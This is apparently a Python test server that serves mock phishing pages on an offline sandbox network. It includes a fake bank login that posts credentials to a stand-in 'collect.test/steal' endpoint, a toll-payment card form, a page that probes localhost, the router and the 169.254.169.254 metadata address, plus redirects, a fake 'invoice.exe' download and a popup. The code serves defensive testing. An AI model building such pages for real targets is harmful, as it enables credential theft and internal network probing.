"""Practice pages for the sandbox tests: scam tricks on a private test network with no
internet. Served as "phish.test" (all names are made up)."""

import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOGIN = b"""<!doctype html><html><head><title>Example Bank - Sign in</title></head><body>
<h1>Example Bank</h1><p>Your account is locked. Sign in to restore access.</p>
<form action="http://collect.test:8080/steal" method="post">
<input type="email" name="email" placeholder="Email"><input type="password" name="pass">
<button>Sign in</button></form></body></html>"""

CARD = b"""<!doctype html><html><head><title>Pay your toll</title></head><body>
<p>Unpaid toll: $4.15</p><form action="/pay" method="post">
<input name="cardnumber" autocomplete="cc-number"><input name="cvv"><input name="expiry">
</form></body></html>"""

LOCAL = b"""<!doctype html><html><head><title>Sneaky</title></head><body><p>Loading...</p>
<img src="http://192.168.1.1/router.png"><img src="http://169.254.169.254/latest/meta-data/">
<script>
fetch("http://127.0.0.1:8000/v1/vpn/status").catch(() => {});
fetch("http://localhost:9999/").catch(() => {});
try { new WebSocket("ws://127.0.0.1:8000/"); } catch (e) {}
</script></body></html>"""

PAGES = {
    "/login": (200, {"Content-Type": "text/html"}, LOGIN),
    "/card": (200, {"Content-Type": "text/html"}, CARD),
    "/local": (200, {"Content-Type": "text/html"}, LOCAL),
    "/r1": (302, {"Location": "/r2"}, b""),
    "/r2": (301, {"Location": "http://phish.test:8080/login"}, b""),
    "/meta": (200, {"Content-Type": "text/html"},
              b'<html><head><meta http-equiv="refresh" content="0; url=/login"></head></html>'),
    "/js": (200, {"Content-Type": "text/html"}, b'<html><script>location.href="/login"</script></html>'),
    "/to-local": (302, {"Location": "http://127.0.0.1:8000/"}, b""),
    "/download": (200, {"Content-Type": "application/octet-stream",
                        "Content-Disposition": 'attachment; filename="invoice.exe"'}, b"MZ" + b"\0" * 100),
    "/popup": (200, {"Content-Type": "text/html"},
               b'<html><head><title>Popup</title></head><script>alert("You won!"); window.open("/login")</script></html>'),
}


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/slow":
            time.sleep(120)
        status, headers, body = PAGES.get(self.path.split("?")[0], (404, {}, b"not found"))
        self.send_response(status)
        for key, value in headers.items():
            self.send_header(key, value)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_POST = do_GET

    def log_message(self, *args):
        pass


ThreadingHTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
